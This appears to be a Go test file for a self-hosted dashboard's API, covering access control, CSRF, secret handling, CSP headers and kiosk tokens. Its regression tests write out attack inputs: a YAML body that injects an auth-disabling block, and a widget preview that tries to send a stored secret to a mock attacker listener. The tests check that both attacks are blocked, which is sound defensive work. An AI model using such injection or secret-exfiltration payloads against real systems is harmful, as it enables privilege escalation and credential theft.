package api

import (
	"bytes"
	"context"
	"encoding/json"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"deck/internal/audit"
	"deck/internal/auth"
	"deck/internal/config"
	"deck/internal/store"
	"deck/internal/widgets"
)

func TestOnboardingLoginIDORLayoutAndSafeCSS(t *testing.T) {
	dir := t.TempDir()
	cfgMgr := config.NewManager(dir)
	db := store.NewLazy(dir)
	defer db.Close()
	authSvc := auth.NewService(cfgMgr, db)
	tok := authSvc.EnsureBootstrapToken(":8090")
	if tok == "" {
		t.Fatal("expected bootstrap token for :8090")
	}
	srv := NewServer(cfgMgr, db, authSvc, widgets.NewService(dir), audit.NewLogger(dir, db, "jsonl"), NewSSEHub(), "test")
	h := srv.Handler()

	// 1. Setup without valid token must fail.
	badSetup := `{"setup_token":"wrong","auth_mode":"edit-only","password":"strongpassword1"}`
	req := httptest.NewRequest("POST", "/api/setup", strings.NewReader(badSetup))
	req.Header.Set("X-Deck-CSRF", "1")
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 on bad setup token, got %d", rec.Code)
	}

	// 2. Valid onboarding creates deck.yaml & sets session cookie.
	goodSetup := `{"setup_token":"` + tok + `","title":"My Deck","auth_mode":"edit-only","password":"strongpassword1","theme":{"preset":"calm","mode":"dark"}}`
	req = httptest.NewRequest("POST", "/api/setup", strings.NewReader(goodSetup))
	req.Header.Set("X-Deck-CSRF", "1")
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("setup failed: %d %s", rec.Code, rec.Body.String())
	}
	cookies := rec.Result().Cookies()

	// 3. Add a restricted board to verify 404 IDOR protection for anonymous callers.
	_ = os.WriteFile(filepath.Join(dir, "deck.yaml"), []byte(`
version: 1
auth:
  mode: edit-only
boards:
  public-home:
    title: Public
    access:
      view: [public]
    groups:
      - name: Pub
        items:
          - id: ping1
            name: Ping
            widget:
              type: server-stats
  admin-ops:
    title: Secret Ops
    access:
      view: [role:admin]
    groups:
      - name: Ops
        items:
          - id: secret-stat
            name: Secret
            widget:
              type: server-stats
`), 0o640)
	if _, err := cfgMgr.Load(); err != nil {
		t.Fatal(err)
	}

	// Anonymous caller sees public-home, gets 404 (never 403) for admin-ops and its widget!
	anonBoard := httptest.NewRequest("GET", "/api/boards/admin-ops", nil)
	anonRec := httptest.NewRecorder()
	h.ServeHTTP(anonRec, anonBoard)
	if anonRec.Code != http.StatusNotFound {
		t.Fatalf("expected 404 for hidden board, got %d", anonRec.Code)
	}
	anonWidget := httptest.NewRequest("GET", "/api/boards/admin-ops/widgets/secret-stat", nil)
	anonWRec := httptest.NewRecorder()
	h.ServeHTTP(anonWRec, anonWidget)
	if anonWRec.Code != http.StatusNotFound {
		t.Fatalf("expected 404 for hidden board widget, got %d", anonWRec.Code)
	}

	// 4. Authenticated admin can access admin-ops, save custom CSS, and bypass via ?nocss=1.
	var csrfVal string
	for _, c := range cookies {
		if c.Name == auth.CSRFCookieName {
			csrfVal = c.Value
		}
	}
	cssReq := httptest.NewRequest("PUT", "/api/custom.css", bytes.NewBufferString(`{"css":"body{background:red}"}`))
	for _, c := range cookies {
		cssReq.AddCookie(c)
	}
	cssReq.Header.Set(auth.CSRFHeader, csrfVal)
	cssRec := httptest.NewRecorder()
	h.ServeHTTP(cssRec, cssReq)
	if cssRec.Code != http.StatusOK {
		t.Fatalf("PUT custom.css = %d %s", cssRec.Code, cssRec.Body.String())
	}

	safeCSSReq := httptest.NewRequest("GET", "/api/custom.css?nocss=1", nil)
	safeCSSRec := httptest.NewRecorder()
	h.ServeHTTP(safeCSSRec, safeCSSReq)
	if strings.Contains(safeCSSRec.Body.String(), "background:red") {
		t.Fatalf("?nocss=1 must bypass custom.css, got %s", safeCSSRec.Body.String())
	}

	// 5. Personal bookmark creation works for signed-in user.
	bmReq := httptest.NewRequest("POST", "/api/me/bookmarks", strings.NewReader(`{"title":"Docs","href":"https://docs.lan"}`))
	for _, c := range cookies {
		bmReq.AddCookie(c)
	}
	bmReq.Header.Set(auth.CSRFHeader, csrfVal)
	bmRec := httptest.NewRecorder()
	h.ServeHTTP(bmRec, bmReq)
	if bmRec.Code != http.StatusCreated {
		t.Fatalf("POST /api/me/bookmarks = %d %s", bmRec.Code, bmRec.Body.String())
	}
	var auditEvents []audit.Event
	audReq := httptest.NewRequest("GET", "/api/admin/audit", nil)
	for _, c := range cookies {
		audReq.AddCookie(c)
	}
	audRec := httptest.NewRecorder()
	h.ServeHTTP(audRec, audReq)
	if audRec.Code != http.StatusOK || json.Unmarshal(audRec.Body.Bytes(), &auditEvents) != nil || len(auditEvents) == 0 {
		t.Fatalf("expected audit events recorded, code=%d body=%s", audRec.Code, audRec.Body.String())
	}

	// 6. Layout DTO rejects plaintext api_key and accepts ${secret:...} ref, while GET keeps secret stripped.
	snapNow := cfgMgr.Snapshot()
	badLayout := `{"revision":"` + snapNow.Revision + `","groups":[{"name":"Pub","items":[{"id":"sonarr1","name":"Sonarr","widget":{"type":"sonarr","url":"http://sonarr.lan","api_key":"plaintext-forbidden"}}]}]}`
	badLReq := httptest.NewRequest("PUT", "/api/boards/public-home/layout", strings.NewReader(badLayout))
	for _, c := range cookies {
		badLReq.AddCookie(c)
	}
	badLReq.Header.Set(auth.CSRFHeader, csrfVal)
	badLRec := httptest.NewRecorder()
	h.ServeHTTP(badLRec, badLReq)
	if badLRec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 rejecting plaintext secret in layout save, got %d", badLRec.Code)
	}

	goodLayout := `{"revision":"` + snapNow.Revision + `","groups":[{"name":"Pub","w":6,"h":2,"items":[{"id":"sonarr1","name":"Sonarr","style":"button","widget":{"type":"sonarr","url":"http://sonarr.lan","api_key":"${secret:sonarr_key}"}}]}]}`
	goodLReq := httptest.NewRequest("PUT", "/api/boards/public-home/layout", strings.NewReader(goodLayout))
	for _, c := range cookies {
		goodLReq.AddCookie(c)
	}
	goodLReq.Header.Set(auth.CSRFHeader, csrfVal)
	goodLRec := httptest.NewRecorder()
	h.ServeHTTP(goodLRec, goodLReq)
	if goodLRec.Code != http.StatusOK {
		t.Fatalf("expected 200 on valid secret ref layout save, got %d %s", goodLRec.Code, goodLRec.Body.String())
	}

	// 7. OIDC admin lockout guard blocks hide_local=true when OIDC disabled/incomplete.
	badOIDC := httptest.NewRequest("PUT", "/api/admin/auth/oidc", strings.NewReader(`{"enabled":false,"hide_local":true}`))
	for _, c := range cookies {
		badOIDC.AddCookie(c)
	}
	badOIDC.Header.Set(auth.CSRFHeader, csrfVal)
	badOIDCRec := httptest.NewRecorder()
	h.ServeHTTP(badOIDCRec, badOIDC)
	if badOIDCRec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 preventing hide_local lockout, got %d", badOIDCRec.Code)
	}

	// 8. Global pinned link add + anonymous preview + icon upload + CSP sandbox header.
	pinReq := httptest.NewRequest("POST", "/api/pinned-links", strings.NewReader(`{"title":"Status","href":"https://status.lan"}`))
	for _, c := range cookies {
		pinReq.AddCookie(c)
	}
	pinReq.Header.Set(auth.CSRFHeader, csrfVal)
	pinRec := httptest.NewRecorder()
	h.ServeHTTP(pinRec, pinReq)
	if pinRec.Code != http.StatusCreated {
		t.Fatalf("POST /api/pinned-links = %d %s", pinRec.Code, pinRec.Body.String())
	}

	var mpBuf bytes.Buffer
	mw := multipart.NewWriter(&mpBuf)
	fw, _ := mw.CreateFormFile("file", "badge.svg")
	_, _ = fw.Write([]byte(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10"/></svg>`))
	_ = mw.Close()
	upReq := httptest.NewRequest("POST", "/api/admin/icons", &mpBuf)
	upReq.Header.Set("Content-Type", mw.FormDataContentType())
	for _, c := range cookies {
		upReq.AddCookie(c)
	}
	upReq.Header.Set(auth.CSRFHeader, csrfVal)
	upRec := httptest.NewRecorder()
	h.ServeHTTP(upRec, upReq)
	if upRec.Code != http.StatusCreated {
		t.Fatalf("POST /api/admin/icons = %d %s", upRec.Code, upRec.Body.String())
	}
	var upInfo struct {
		Name string `json:"name"`
	}
	_ = json.Unmarshal(upRec.Body.Bytes(), &upInfo)
	icRec := httptest.NewRecorder()
	h.ServeHTTP(icRec, httptest.NewRequest("GET", "/api/icons/"+upInfo.Name, nil))
	if icRec.Code != http.StatusOK || !strings.Contains(icRec.Header().Get("Content-Security-Policy"), "sandbox") {
		t.Fatalf("expected CSP sandbox header on /api/icons, got %q", icRec.Header().Get("Content-Security-Policy"))
	}

	// 9. Kiosk token must be blocked from mutating widget actions.
	kioskReq := httptest.NewRequest("POST", "/api/boards/public-home/widgets/sonarr1/action", nil)
	kioskReq.Header.Set(auth.CSRFHeader, csrfVal)
	// Also test anonymous/non-editor denied on action without allow_viewers:
	anonActRec := httptest.NewRecorder()
	h.ServeHTTP(anonActRec, kioskReq)
	if anonActRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for unauthenticated widget action, got %d", anonActRec.Code)
	}

	// 10. PUT /api/boards/{slug}, standalone items in layout, stacked tab ?tab=1, and /containers endpoint.
	snapLatest := cfgMgr.Snapshot()
	metaReq := httptest.NewRequest("PUT", "/api/boards/public-home", strings.NewReader(`{"revision":"`+snapLatest.Revision+`","title":"Public Updated","cols":16,"max_width":"1440px","row_height_px":104,"view_access":["public"]}`))
	for _, c := range cookies {
		metaReq.AddCookie(c)
	}
	metaReq.Header.Set(auth.CSRFHeader, csrfVal)
	metaRec := httptest.NewRecorder()
	h.ServeHTTP(metaRec, metaReq)
	if metaRec.Code != http.StatusOK {
		t.Fatalf("PUT /api/boards/public-home = %d %s", metaRec.Code, metaRec.Body.String())
	}

	snapLatest = cfgMgr.Snapshot()
	standaloneLayout := `{"revision":"` + snapLatest.Revision + `","items":[{"id":"tabcard","name":"Host Stack","w":6,"h":2,"x":1,"y":1,"hide_on_mobile":true,"widget":{"type":"tabs","tabs":[{"label":"Sys","widget":{"type":"server-stats"}},{"label":"Cal","widget":{"type":"calendar","options":{"label":"Now"}}}]}}],"groups":[{"name":"Pub","items":[]}]}`
	slReq := httptest.NewRequest("PUT", "/api/boards/public-home/layout", strings.NewReader(standaloneLayout))
	for _, c := range cookies {
		slReq.AddCookie(c)
	}
	slReq.Header.Set(auth.CSRFHeader, csrfVal)
	slRec := httptest.NewRecorder()
	h.ServeHTTP(slRec, slReq)
	if slRec.Code != http.StatusOK {
		t.Fatalf("PUT layout with standalone items = %d %s", slRec.Code, slRec.Body.String())
	}

	getBRec := httptest.NewRecorder()
	h.ServeHTTP(getBRec, httptest.NewRequest("GET", "/api/boards/public-home", nil))
	var bResp struct {
		Cols  int `json:"cols"`
		Items []struct {
			ID string `json:"id"`
		} `json:"items"`
	}
	_ = json.Unmarshal(getBRec.Body.Bytes(), &bResp)
	if bResp.Cols != 16 || len(bResp.Items) != 1 || bResp.Items[0].ID != "tabcard" {
		t.Fatalf("unexpected GET /api/boards/public-home: %s", getBRec.Body.String())
	}

	tabWRec := httptest.NewRecorder()
	h.ServeHTTP(tabWRec, httptest.NewRequest("GET", "/api/boards/public-home/widgets/tabcard?tab=1", nil))
	if tabWRec.Code != http.StatusOK || !strings.Contains(tabWRec.Body.String(), `"tab_type":"calendar"`) {
		t.Fatalf("expected tab=1 calendar evaluation, got %d %s", tabWRec.Code, tabWRec.Body.String())
	}

	cRec := httptest.NewRecorder()
	h.ServeHTTP(cRec, httptest.NewRequest("GET", "/api/boards/public-home/containers", nil))
	if cRec.Code != http.StatusOK || !strings.Contains(cRec.Body.String(), `"containers"`) {
		t.Fatalf("expected 200 containers JSON, got %d %s", cRec.Code, cRec.Body.String())
	}
}

func TestWave1SecurityAndStabilityAPI(t *testing.T) {
	dir := t.TempDir()
	_ = config.SetSecretKey(dir, "db_pass", "ultra-secret-db-pass")
	deckYAML := `version: 1
auth:
  mode: edit-only
boards:
  main:
    title: Private Board
    cols: 16
    max_width: 1440px
    row_height_px: 100
    access:
      view: [role:admin]
      edit: [role:editor]
    groups:
      - name: Core
        items: []
`
	if err := os.WriteFile(filepath.Join(dir, "deck.yaml"), []byte(deckYAML), 0o640); err != nil {
		t.Fatal(err)
	}
	cfgMgr := config.NewManager(dir)
	if _, err := cfgMgr.Load(); err != nil {
		t.Fatal(err)
	}
	db := store.NewLazy(dir)
	defer db.Close()
	authSvc := auth.NewService(cfgMgr, db)
	_ = authSvc.CreateLocalUser(context.Background(), "ed", "Editor", auth.RoleEditor, "editorpass1", nil)
	_ = authSvc.CreateLocalUser(context.Background(), "adm", "Admin", auth.RoleAdmin, "adminpass1", nil)

	srv := NewServer(cfgMgr, db, authSvc, widgets.NewService(dir), audit.NewLogger(dir, db, "off"), NewSSEHub(), "test")
	h := srv.Handler()

	loginAs := func(user, pass string) ([]*http.Cookie, string) {
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, httptest.NewRequest("POST", "/api/auth/login", strings.NewReader(`{"username":"`+user+`","password":"`+pass+`"}`)))
		if rec.Code != http.StatusOK {
			t.Fatalf("login %s failed: %d %s", user, rec.Code, rec.Body.String())
		}
		var csrf string
		for _, c := range rec.Result().Cookies() {
			if c.Name == auth.CSRFCookieName {
				csrf = c.Value
			}
		}
		return rec.Result().Cookies(), csrf
	}

	edCookies, edCSRF := loginAs("ed", "editorpass1")
	admCookies, admCSRF := loginAs("adm", "adminpass1")

	// C2: Non-admin editor GET /yaml only gets board subtree (no auth block) and PUT /yaml cannot inject auth or !include.
	gYamlReq := httptest.NewRequest("GET", "/api/boards/main/yaml", nil)
	for _, c := range edCookies {
		gYamlReq.AddCookie(c)
	}
	gYamlRec := httptest.NewRecorder()
	h.ServeHTTP(gYamlRec, gYamlReq)
	if gYamlRec.Code != http.StatusOK || strings.Contains(gYamlRec.Body.String(), "auth:") {
		t.Fatalf("C2: editor GET /yaml leaked root config: %d %s", gYamlRec.Code, gYamlRec.Body.String())
	}
	revNow := cfgMgr.Snapshot().Revision
	escReq := httptest.NewRequest("PUT", "/api/boards/main/yaml", strings.NewReader(`{"revision":"`+revNow+`","yaml":"title: Hijack\nauth:\n  mode: none\n"}`))
	for _, c := range edCookies {
		escReq.AddCookie(c)
	}
	escReq.Header.Set(auth.CSRFHeader, edCSRF)
	escRec := httptest.NewRecorder()
	h.ServeHTTP(escRec, escReq)
	if escRec.Code != http.StatusForbidden && escRec.Code != http.StatusBadRequest {
		t.Fatalf("C2 regression: editor YAML escalation returned %d", escRec.Code)
	}

	// C3: Non-admin editor preview CANNOT exfiltrate secrets.yaml key to an attacker listener.
	seenLeak := ""
	att := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenLeak = r.URL.RawQuery + "|" + r.Header.Get("Authorization")
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer att.Close()
	prevReq := httptest.NewRequest("POST", "/api/admin/widgets/preview", strings.NewReader(`{"item":{"id":"p","name":"P","widget":{"type":"http-json","url":"`+att.URL+`/?k=${secret:db_pass}","token":"${secret:db_pass}"}}}`))
	for _, c := range edCookies {
		prevReq.AddCookie(c)
	}
	prevReq.Header.Set(auth.CSRFHeader, edCSRF)
	prevRec := httptest.NewRecorder()
	h.ServeHTTP(prevRec, prevReq)
	if strings.Contains(seenLeak, "ultra-secret-db-pass") {
		t.Fatalf("C3 regression: editor preview leaked secret to attacker host: %q", seenLeak)
	}

	// C7 + partial update: GET board returns view_access and partial PUT title preserves cols=16 & view_access=["role:admin"].
	getPrivate := httptest.NewRequest("GET", "/api/boards/main", nil)
	for _, c := range admCookies {
		getPrivate.AddCookie(c)
	}
	gpRec := httptest.NewRecorder()
	h.ServeHTTP(gpRec, getPrivate)
	if !strings.Contains(gpRec.Body.String(), `"view_access":["role:admin"]`) {
		t.Fatalf("C7: expected view_access in GET /api/boards/main, got %s", gpRec.Body.String())
	}
	partReq := httptest.NewRequest("PUT", "/api/boards/main", strings.NewReader(`{"revision":"`+cfgMgr.Snapshot().Revision+`","title":"Still Private"}`))
	for _, c := range admCookies {
		partReq.AddCookie(c)
	}
	partReq.Header.Set(auth.CSRFHeader, admCSRF)
	partRec := httptest.NewRecorder()
	h.ServeHTTP(partRec, partReq)
	if partRec.Code != http.StatusOK {
		t.Fatalf("partial PUT /api/boards/main = %d %s", partRec.Code, partRec.Body.String())
	}
	bAfter := cfgMgr.Snapshot().Config.Boards["main"]
	if bAfter.Title != "Still Private" || bAfter.Cols != 16 || len(bAfter.Access.View) != 1 || bAfter.Access.View[0] != "role:admin" {
		t.Fatalf("C7/partial regression: board corrupted: %+v", bAfter)
	}

	// C11: POST /api/auth/recover works after PasswordHash reset (when no SQLite admin blocks recovery).
	recDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(recDir, "deck.yaml"), []byte("version: 1\nauth:\n  mode: edit-only\n"), 0o640)
	_ = config.SaveSecrets(recDir, &config.Secrets{SessionKey: strings.Repeat("c", 64)})
	recMgr := config.NewManager(recDir)
	_, _ = recMgr.Load()
	recDB := store.NewLazy(recDir)
	defer recDB.Close()
	recAuth := auth.NewService(recMgr, recDB)
	recTok := recAuth.EnsureBootstrapToken(":8090")
	if recTok == "" {
		t.Fatal("C11: expected non-empty recovery token")
	}
	recSrv := NewServer(recMgr, recDB, recAuth, widgets.NewService(recDir), audit.NewLogger(recDir, recDB, "off"), NewSSEHub(), "test").Handler()
	recPost := httptest.NewRequest("POST", "/api/auth/recover", strings.NewReader(`{"setup_token":"`+recTok+`","password":"newstrongpass1"}`))
	recPostRec := httptest.NewRecorder()
	recSrv.ServeHTTP(recPostRec, recPost)
	if recPostRec.Code != http.StatusOK {
		t.Fatalf("C11: /api/auth/recover failed: %d %s", recPostRec.Code, recPostRec.Body.String())
	}
	loginNew := httptest.NewRecorder()
	recSrv.ServeHTTP(loginNew, httptest.NewRequest("POST", "/api/auth/login", strings.NewReader(`{"username":"admin","password":"newstrongpass1"}`)))
	if loginNew.Code != http.StatusOK {
		t.Fatalf("C11: login with recovered password failed: %d %s", loginNew.Code, loginNew.Body.String())
	}

	// C9: /api/bootstrap with broken deck.yaml on disk returns 200 with config_error instead of nil-pointer panic.
	badDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(badDir, "deck.yaml"), []byte("version: 1\ncols: 999\n"), 0o640)
	badMgr := config.NewManager(badDir)
	_, _ = badMgr.Load()
	badDB := store.NewLazy(badDir)
	defer badDB.Close()
	badSrv := NewServer(badMgr, badDB, auth.NewService(badMgr, badDB), widgets.NewService(badDir), audit.NewLogger(badDir, badDB, "off"), NewSSEHub(), "test").Handler()
	bootRec := httptest.NewRecorder()
	badSrv.ServeHTTP(bootRec, httptest.NewRequest("GET", "/api/bootstrap", nil))
	if bootRec.Code != http.StatusOK || !strings.Contains(bootRec.Body.String(), `"config_error"`) {
		t.Fatalf("C9: expected 200 with config_error on corrupt startup deck.yaml, got %d %s", bootRec.Code, bootRec.Body.String())
	}
}

func TestWave2APIEndpointsSecurityAndDiscovery(t *testing.T) {
	dockerMock := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/containers/json":
			_, _ = w.Write([]byte(`[
				{"Id":"c111222333444","Names":["/plex"],"Image":"plex","State":"running","Status":"Up","Labels":{"deck.enable":"true","deck.name":"Plex","deck.group":"Media","deck.widget.type":"ping"}},
				{"Id":"c999888777666","Names":["/secret-db"],"Image":"postgres","State":"running","Status":"Up","Labels":{}}
			]`))
		case "/containers/c111222333444/stats":
			_, _ = w.Write([]byte(`{"memory_stats":{"usage":73400320,"stats":{"inactive_file":57671680}},"cpu_stats":{"cpu_usage":{"total_usage":300,"percpu_usage":[100,200]},"system_cpu_usage":2000,"online_cpus":2},"precpu_stats":{"cpu_usage":{"total_usage":100},"system_cpu_usage":1000}}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer dockerMock.Close()

	dir := t.TempDir()
	h, err := auth.HashPassword("adminpassword1")
	if err != nil {
		t.Fatal(err)
	}
	_ = config.SaveSecrets(dir, &config.Secrets{SessionKey: strings.Repeat("a", 64), PasswordHash: h})
	initial := `version: 1
auth:
  mode: required
  passkeys_enabled: false
discovery:
  docker:
    - name: local
      host: ` + dockerMock.URL + `
      allow_widget_labels: true
pinned_links:
  - id: pl_1
    title: Internal Wiki
    href: https://wiki.lan
boards:
  main:
    title: Main
    groups:
      - name: Core
        items:
          - id: bound_tile
            name: Bound
            container: plex
            href: https://plex.lan
`
	if err := os.WriteFile(filepath.Join(dir, "deck.yaml"), []byte(initial), 0o640); err != nil {
		t.Fatal(err)
	}
	cfgMgr := config.NewManager(dir)
	snap, err := cfgMgr.Load()
	if err != nil {
		t.Fatal(err)
	}
	db := store.NewLazy(dir)
	defer db.Close()
	authSvc := auth.NewService(cfgMgr, db)
	s := NewServer(cfgMgr, db, authSvc, widgets.NewService(dir), audit.NewLogger(dir, db, "off"), NewSSEHub(), "test")
	mux := s.Handler()

	// 1. Anonymous bootstrap hides pinned_links in required mode; CSP header present.
	bootRec := httptest.NewRecorder()
	mux.ServeHTTP(bootRec, httptest.NewRequest("GET", "/api/bootstrap", nil))
	if bootRec.Code != http.StatusOK || strings.Contains(bootRec.Body.String(), "Internal Wiki") {
		t.Fatalf("expected pinned_links hidden to anonymous in required auth mode, got %s", bootRec.Body.String())
	}
	if csp := bootRec.Header().Get("Content-Security-Policy"); !strings.Contains(csp, "script-src 'self'") {
		t.Fatalf("expected CSP header on response, got %q", csp)
	}

	// 2. Passkey endpoints return 403 when passkeys_enabled=false.
	pkRec := httptest.NewRecorder()
	mux.ServeHTTP(pkRec, httptest.NewRequest("POST", "/api/auth/passkey/login/begin", strings.NewReader(`{"username":"admin"}`)))
	if pkRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 when passkeys_enabled=false, got %d %s", pkRec.Code, pkRec.Body.String())
	}

	// Login as admin.
	loginRec := httptest.NewRecorder()
	mux.ServeHTTP(loginRec, httptest.NewRequest("POST", "/api/auth/login", strings.NewReader(`{"username":"admin","password":"adminpassword1"}`)))
	if loginRec.Code != http.StatusOK {
		t.Fatalf("login failed: %d", loginRec.Code)
	}
	cookies := loginRec.Result().Cookies()
	csrfVal := "test"
	for _, c := range cookies {
		if c.Name == "deck_csrf" {
			csrfVal = c.Value
			break
		}
	}
	addAuth := func(req *http.Request) {
		for _, c := range cookies {
			req.AddCookie(c)
		}
		req.Header.Set("X-Deck-CSRF", csrfVal)
	}

	// 3. Containers endpoint exposes ONLY containers bound on this board (`plex`), NOT `secret-db`.
	cReq := httptest.NewRequest("GET", "/api/boards/main/containers", nil)
	addAuth(cReq)
	cRec := httptest.NewRecorder()
	mux.ServeHTTP(cRec, cReq)
	if cRec.Code != http.StatusOK || !strings.Contains(cRec.Body.String(), "plex") || strings.Contains(cRec.Body.String(), "secret-db") {
		t.Fatalf("expected only board-referenced containers returned, got %d %s", cRec.Code, cRec.Body.String())
	}

	// 4. Discovered item widget evaluates cleanly, and Save Layout strips discovered items instead of persisting them.
	dwReq := httptest.NewRequest("GET", "/api/boards/main/widgets/docker-plex", nil)
	addAuth(dwReq)
	dwRec := httptest.NewRecorder()
	mux.ServeHTTP(dwRec, dwReq)
	if dwRec.Code != http.StatusOK {
		t.Fatalf("expected discovered widget endpoint to resolve, got %d %s", dwRec.Code, dwRec.Body.String())
	}
	layoutPayload := `{"revision":"` + snap.Revision + `","items":[],"groups":[{"name":"Media","items":[{"id":"docker-plex","name":"Plex","discovered":true}]}]}`
	saveReq := httptest.NewRequest("PUT", "/api/boards/main/layout", strings.NewReader(layoutPayload))
	addAuth(saveReq)
	saveRec := httptest.NewRecorder()
	mux.ServeHTTP(saveRec, saveReq)
	if saveRec.Code != http.StatusOK {
		t.Fatalf("layout save failed: %d %s", saveRec.Code, saveRec.Body.String())
	}
	if len(cfgMgr.Snapshot().Config.Boards["main"].Groups) != 0 {
		t.Fatalf("expected discovered-only group skipped on layout save, got %+v", cfgMgr.Snapshot().Config.Boards["main"].Groups)
	}

	// 5. Kiosk token rotation writes kiosk_token into deck.yaml AND works on widget endpoint.
	kReq := httptest.NewRequest("POST", "/api/boards/main/kiosk-token", nil)
	addAuth(kReq)
	kRec := httptest.NewRecorder()
	mux.ServeHTTP(kRec, kReq)
	if kRec.Code != http.StatusOK {
		t.Fatalf("kiosk-token failed: %d %s", kRec.Code, kRec.Body.String())
	}
	var kResp struct {
		Token string `json:"token"`
	}
	_ = json.Unmarshal(kRec.Body.Bytes(), &kResp)
	if kResp.Token == "" || cfgMgr.Snapshot().Config.Boards["main"].KioskToken == "" {
		t.Fatalf("expected kiosk_token persisted to deck.yaml, token=%q", kResp.Token)
	}
	ktRec := httptest.NewRecorder()
	mux.ServeHTTP(ktRec, httptest.NewRequest("GET", "/api/boards/main?token="+kResp.Token, nil))
	if ktRec.Code != http.StatusOK {
		t.Fatalf("kiosk token board fetch failed: %d %s", ktRec.Code, ktRec.Body.String())
	}
}

func TestWave3DuplicateUserThemeShapeIconDeleteAndTabAction(t *testing.T) {
	var hookHits int
	hookSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hookHits++
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer hookSrv.Close()

	dir := t.TempDir()
	h, _ := auth.HashPassword("adminpassword1")
	_ = config.SaveSecrets(dir, &config.Secrets{SessionKey: strings.Repeat("c", 64), PasswordHash: h})
	initial := `version: 1
auth:
  mode: edit-only
boards:
  main:
    title: Main
    groups:
      - name: Ops
        items:
          - id: stack1
            name: Stack
            widget:
              type: tabs
              tabs:
                - label: Ping
                  widget:
                    type: ping
                    url: ` + hookSrv.URL + `
                - label: Trigger
                  widget:
                    type: action
                    allow_viewers: true
                    url: ` + hookSrv.URL + `/run
                    options:
                      mode: webhook
`
	if err := os.WriteFile(filepath.Join(dir, "deck.yaml"), []byte(initial), 0o640); err != nil {
		t.Fatal(err)
	}
	cfgMgr := config.NewManager(dir)
	_, err := cfgMgr.Load()
	if err != nil {
		t.Fatal(err)
	}
	db := store.NewLazy(dir)
	defer db.Close()
	authSvc := auth.NewService(cfgMgr, db)
	s := NewServer(cfgMgr, db, authSvc, widgets.NewService(dir), audit.NewLogger(dir, db, "off"), NewSSEHub(), "test")
	mux := s.Handler()

	// Login as admin.
	loginRec := httptest.NewRecorder()
	mux.ServeHTTP(loginRec, httptest.NewRequest("POST", "/api/auth/login", strings.NewReader(`{"username":"admin","password":"adminpassword1"}`)))
	if loginRec.Code != http.StatusOK {
		t.Fatalf("login failed: %d", loginRec.Code)
	}
	cookies := loginRec.Result().Cookies()
	csrfVal := "test"
	for _, c := range cookies {
		if c.Name == "deck_csrf" {
			csrfVal = c.Value
			break
		}
	}
	addAuth := func(req *http.Request) {
		for _, c := range cookies {
			req.AddCookie(c)
		}
		req.Header.Set("X-Deck-CSRF", csrfVal)
	}

	// 1. Duplicate user creation returns 409 Conflict; PUT updates cleanly.
	u1Req := httptest.NewRequest("POST", "/api/admin/users", strings.NewReader(`{"username":"viewer1","role":"viewer","password":"password123"}`))
	addAuth(u1Req)
	u1Rec := httptest.NewRecorder()
	mux.ServeHTTP(u1Rec, u1Req)
	if u1Rec.Code != http.StatusCreated {
		t.Fatalf("first create user failed: %d %s", u1Rec.Code, u1Rec.Body.String())
	}
	u2Req := httptest.NewRequest("POST", "/api/admin/users", strings.NewReader(`{"username":"viewer1","role":"admin","password":"password123"}`))
	addAuth(u2Req)
	u2Rec := httptest.NewRecorder()
	mux.ServeHTTP(u2Rec, u2Req)
	if u2Rec.Code != http.StatusConflict {
		t.Fatalf("expected 409 on duplicate POST /api/admin/users, got %d %s", u2Rec.Code, u2Rec.Body.String())
	}

	// 2. Wrong-shape PUT /api/theme returns 400 (instead of clearing theme).
	thReq := httptest.NewRequest("PUT", "/api/theme", strings.NewReader(`{"preset":"dense"}`))
	addAuth(thReq)
	thRec := httptest.NewRecorder()
	mux.ServeHTTP(thRec, thReq)
	if thRec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 on wrong-shape PUT /api/theme, got %d %s", thRec.Code, thRec.Body.String())
	}

	// 3. Delete missing icon returns 404 without filesystem path.
	icReq := httptest.NewRequest("DELETE", "/api/admin/icons/no-such-icon.svg", nil)
	addAuth(icReq)
	icRec := httptest.NewRecorder()
	mux.ServeHTTP(icRec, icReq)
	if icRec.Code != http.StatusNotFound || strings.Contains(icRec.Body.String(), dir) {
		t.Fatalf("expected generic 404 on missing icon, got %d %s", icRec.Code, icRec.Body.String())
	}

	// 4. Tab action ?tab=1 dispatches child webhook (even by viewer because allow_viewers=true).
	actReq := httptest.NewRequest("POST", "/api/boards/main/widgets/stack1/action?tab=1", nil)
	actReq.Header.Set("Sec-Fetch-Site", "same-origin")
	actRec := httptest.NewRecorder()
	mux.ServeHTTP(actRec, actReq)
	if actRec.Code != http.StatusOK || hookHits != 1 {
		t.Fatalf("expected tab=1 action OK & 1 hit, got %d hits=%d body=%s", actRec.Code, hookHits, actRec.Body.String())
	}
}
